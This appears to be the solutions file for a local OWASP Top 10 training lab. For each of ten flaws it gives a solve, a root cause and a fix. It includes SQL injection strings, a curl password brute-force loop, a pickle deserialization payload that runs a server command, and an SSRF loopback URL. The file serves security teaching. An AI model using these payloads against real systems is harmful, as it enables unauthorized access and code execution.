# Solutions & Remediation Notes

Spoilers ahead — try each challenge yourself first.

---

## A01 — Broken Access Control (IDOR)
**Solve:** Log in at `/a01/login` with `alice` / `alice123`. You land on
`/a01/account/1`. Change the URL to `/a01/account/2` — the server never
checks that the requested account id matches your session's user id, so you
see bob's private note, which contains the flag.

**Root cause:** missing authorization check on object access; only
authentication was checked.
**Fix:** verify `session['a01_uid'] == uid` (or use indirect references /
per-object ACL checks) before returning data.

## A02 — Cryptographic Failures
**Solve:** View page source on `/a02`. An HTML comment reveals the scheme
(XOR with static key `"vault42"`, then base64). Base64-decode the
ciphertext, XOR each byte with the repeating key `vault42`, and you get the
flag.

**Root cause:** "encryption" that is actually a reversible, hardcoded-key
encoding — no real confidentiality guarantee.
**Fix:** use vetted crypto libraries and modern authenticated encryption
(e.g. AES-GCM) with keys from a secrets manager, never hardcoded/committed.

## A03 — Injection
**Solve:** At `/a03/login`, submit username `admin' -- ` (or
`' OR '1'='1' --`) with any password. The server builds
`SELECT ... WHERE username='admin' -- ' AND password='...'` — everything
after `--` is a SQL comment, so the password check is bypassed and the query
returns admin's row including the flag.

**Root cause:** untrusted input concatenated directly into a SQL string.
**Fix:** parameterized queries / prepared statements (`?` placeholders),
never string-format user input into SQL.

## A04 — Insecure Design
**Solve:** At `/a04/shop`, buy a negative quantity of `widget`, e.g.
`qty = -2000`. `total = price * qty` becomes very negative, and
`balance -= total` therefore *increases* your balance well past 10000.
Then buy `flag_item` (qty 1) to get the flag.

**Root cause:** the app trusted client-supplied quantity with no
server-side validation of business rules (quantity must be positive,
purchases must be affordable both ways).
**Fix:** validate business invariants server-side regardless of client
input (qty > 0, balance can't go negative, etc.) — this is a design-level
control, not just an input filter.

## A05 — Security Misconfiguration
**Solve:** Browse to `/static/app.py.bak`. Flask happily serves it as a
static file because it was left in the `static/` directory; the comment
inside contains the flag.

**Root cause:** unnecessary/legacy files reachable from a production web
root; no hardening of what gets deployed or served.
**Fix:** never deploy backup/temp files into web-served directories; use
`.dockerignore`/deployment allow-lists; disable directory listing; run
periodic config/asset audits.

## A06 — Vulnerable and Outdated Components
**Solve:** The dependency list on `/a06` includes `lodash@4.17.15`, an old
version with a documented prototype-pollution CVE. Look it up in a CVE
database (e.g. nvd.nist.gov) and submit `CVE-2021-23337`.

**Root cause:** components aren't tracked/updated, so known, publicly
documented vulnerabilities remain exploitable.
**Fix:** maintain a software bill of materials (SBOM), run automated
dependency scanning (Dependabot, `npm audit`, `pip-audit`, Snyk, etc.) in CI,
and patch on a defined cadence.

## A07 — Identification and Authentication Failures
**Solve:** At `/a07/login`, the account is `admin` and there's no rate
limiting or lockout. A short scripted/manual brute force against a small
common-password list finds `admin123` quickly.

Example (run against your own local instance only):
```bash
for p in admin admin123 password 123456 letmein; do
  curl -s -c - -d "username=admin&password=$p" http://127.0.0.1:5000/a07/login | grep -q flag && echo "FOUND: $p"
done
```

**Root cause:** weak password + no brute-force protections (lockout,
rate limiting, CAPTCHA, MFA).
**Fix:** enforce strong password policy, add rate limiting/lockout/backoff,
support MFA, and monitor for credential-stuffing patterns.

## A08 — Software and Data Integrity Failures (insecure deserialization)
**Solve:** `/a08` runs `pickle.loads()` on whatever base64 blob you POST.
Craft a payload whose `__reduce__` method runs a command and returns its
output, so the app's own "print the object" behavior leaks the result:

```python
import pickle, base64, subprocess

class Exploit:
    def __reduce__(self):
        return (subprocess.check_output, (["cat", "flag_a08.txt"],))

payload = base64.b64encode(pickle.dumps(Exploit())).decode()
print(payload)
```

POST that string as the `data` field on `/a08`. The server executes
`subprocess.check_output(["cat", "flag_a08.txt"])` during unpickling and the
result (the flag) is rendered back in the response.

**Root cause:** deserializing untrusted data with a format (`pickle`) that
allows arbitrary code execution by design.
**Fix:** never unpickle untrusted input. Use safe data formats (JSON) for
anything crossing a trust boundary; if you must deserialize complex objects,
use signed/integrity-checked payloads and an allow-list of types.

## A09 — Security Logging and Monitoring Failures
**Solve:** `/static/logs.txt` is publicly reachable and contains a leaked
debug token: `dbg_9f83af1c7`. Visit
`/a09/secret?token=dbg_9f83af1c7` to get the flag.

**Root cause:** sensitive log content exposed without access control, and no
detection/alerting on unusual access to that log or to the "secret" admin
endpoint.
**Fix:** never write secrets to logs; restrict log storage access; centralize
logs with monitoring/alerting on anomalous access; rotate any credential
that may have leaked.

## A10 — Server-Side Request Forgery (SSRF)
**Solve:** On `/a10`, submit the URL
`http://127.0.0.1:5000/internal/flag`. The server itself fetches that URL on
your behalf, and since the request now originates from `127.0.0.1`, the
"internal only" check passes and the response (containing the flag) is
echoed back to you.

**Root cause:** a server-side fetch feature accepts arbitrary user-supplied
URLs, including loopback/internal addresses, and an "internal only" check
relied solely on source IP.
**Fix:** allow-list permitted destination hosts/schemes, block
requests to private/loopback/link-local IP ranges (including after DNS
resolution and redirects), and don't rely on network position alone for
"internal" endpoints — require real authentication there too.

---

## Mapping cheat-sheet

| Category | This lab's flaw class |
|---|---|
| A01 Broken Access Control | IDOR |
| A02 Cryptographic Failures | Weak/hardcoded "encryption" |
| A03 Injection | SQL injection |
| A04 Insecure Design | Business logic abuse |
| A05 Security Misconfiguration | Exposed backup file |
| A06 Vulnerable & Outdated Components | Known-CVE dependency |
| A07 Auth Failures | No brute-force protection |
| A08 Software & Data Integrity Failures | Insecure deserialization |
| A09 Logging & Monitoring Failures | Exposed log / leaked token |
| A10 SSRF | Unrestricted server-side URL fetch |
